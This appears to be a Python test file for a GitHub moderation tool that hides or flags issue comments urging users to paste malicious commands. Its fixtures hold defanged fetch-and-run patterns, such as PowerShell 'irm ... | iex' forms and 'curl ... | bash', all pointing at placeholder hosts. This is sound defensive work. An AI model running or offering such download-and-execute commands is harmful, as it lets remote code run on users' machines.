"""Inert text fixtures and mocked API calls only."""
from contextlib import redirect_stdout
from io import StringIO
import unittest
from unittest.mock import call, patch

from tools import comment_moderation as mod

REPO = "example/project"
URL = "https://github.com/example/project/issues/10#issuecomment-123"
# Deliberately incomplete syntax, no working payload or destination.
MATCH = "Example\n" + "IEX" + " (" + "IRM" + " [placeholder {0}] -f"
COMMENT = {"node_id": "example-id", "html_url": URL, "body": MATCH}
LIVE = {"body": MATCH, "isMinimized": False, "viewerCanMinimize": True,
        "repository": {"nameWithOwner": REPO}}


def lookup(**changes):
    return {"data": {"node": {**LIVE, **changes}}}


class Classification(unittest.TestCase):
    def test_high_confidence(self):
        for text in (MATCH, "Paste this\nInvoke-RestMethod https://example.invalid/ | Invoke-Expression",
                     "Open PowerShell\n" + "iex" + " (iwr https://example.invalid/", "iex irm\n" + MATCH):
            with self.subTest(text=text):
                self.assertEqual(mod.classify(text)[0], "hide")

    def test_review_only(self):
        for text in ("Do not run this\n" + MATCH, "> " + MATCH.splitlines()[1],
                     "curl https://example.invalid/ | bash", "pwsh -EncodedCommand [redacted]",
                     "Run this https://example.invalid/demo.exe", "iex (irm [placeholder]",
                     "A suspected phishing attempt\n" + MATCH):
            with self.subTest(text=text):
                self.assertEqual(mod.classify(text)[0], "review")

    def test_ordinary_comments(self):
        for text in ("", "Try a lower --spec value", "Open PowerShell and paste: cmake --build build",
                     "curl https://example.invalid/data | jq", "irm https://example.invalid/",
                     "Here is a paste of my build log\nInvoke-Expression $local", "irm " * 16000):
            with self.subTest(text=text[:50]):
                self.assertEqual(mod.classify(text)[0], "allow")


class Moderation(unittest.TestCase):
    @patch.object(mod, "api")
    def test_created_and_edited(self, api):
        for action in ("created", "edited"):
            api.reset_mock()
            api.side_effect = [lookup(), {"data": {"minimizeComment": {"minimizedComment": {"isMinimized": True}}}}]
            summary = StringIO()
            mod.run(REPO, "issue_comment", {"action": action, "comment": COMMENT}, summary)
            self.assertEqual(api.call_args_list, [
                call("graphql", query=mod.LOOKUP, variables={"id": "example-id"}),
                call("graphql", query=mod.HIDE, variables={"id": "example-id"})])
            self.assertIn("hidden", summary.getvalue())
            self.assertNotIn(MATCH, summary.getvalue())

    @patch.object(mod, "api")
    def test_no_mutation_on_stale_or_hidden(self, api):
        for response in (lookup(body="edited"), lookup(isMinimized=True), {"data": {"node": None}}):
            api.reset_mock()
            api.return_value = response
            self.assertEqual(mod.moderate(REPO, COMMENT, False)[0], "skip")
            api.assert_called_once()

    @patch.object(mod, "api")
    def test_permissions_and_scope(self, api):
        for response in (lookup(viewerCanMinimize=False), lookup(repository={"nameWithOwner": "other/project"})):
            api.reset_mock()
            api.return_value = response
            with self.assertRaises(RuntimeError):
                mod.moderate(REPO, COMMENT, False)
            api.assert_called_once()

    @patch.object(mod, "api")
    def test_manual_scan_never_writes(self, api):
        api.side_effect = [[dict(COMMENT, body="normal")] * 100, [COMMENT]]
        summary, log = StringIO(), StringIO()
        with redirect_stdout(log):
            mod.run(REPO, "workflow_dispatch", {"inputs": {"pages": "3"}}, summary)
        self.assertEqual(api.call_count, 2)
        for page, request in enumerate(api.call_args_list, 1):
            self.assertIn(f"repos/{REPO}/issues/comments?", request.args[0])
            self.assertTrue(request.args[0].endswith(f"&page={page}"))
        self.assertIn("Checked 101", summary.getvalue())
        self.assertIn(URL, summary.getvalue())
        self.assertIn("::warning::", log.getvalue())
        self.assertNotIn(MATCH, summary.getvalue() + log.getvalue())

    @patch.object(mod, "api")
    def test_no_request_for_unexpected_event_or_excess_pages(self, api):
        for pages in ("0", "21"):
            with self.assertRaises(ValueError):
                mod.run(REPO, "workflow_dispatch", {"inputs": {"pages": pages}}, StringIO())
        with self.assertRaises(ValueError):
            mod.run(REPO, "issue_comment", {"action": "deleted"}, StringIO())
        api.assert_not_called()

    @patch.object(mod, "api")
    def test_review_does_not_echo_user_text(self, api):
        summary, log = StringIO(), StringIO()
        with redirect_stdout(log):
            comment = dict(COMMENT, body="malware\n::warning::USER_TEXT\n" + MATCH)
            mod.run(REPO, "issue_comment", {"action": "created", "comment": comment}, summary)
        api.assert_not_called()
        self.assertNotIn("USER_TEXT", summary.getvalue() + log.getvalue())

    @patch.object(mod.subprocess, "run")
    def test_api_error_does_not_echo_response(self, run):
        run.return_value.returncode = 0
        run.return_value.stdout = '{"errors":[{"message":"USER_TEXT"}]}'
        with self.assertRaisesRegex(RuntimeError, "^GitHub GraphQL request failed$"):
            mod.api("graphql", query=mod.LOOKUP, variables={"id": "test"})
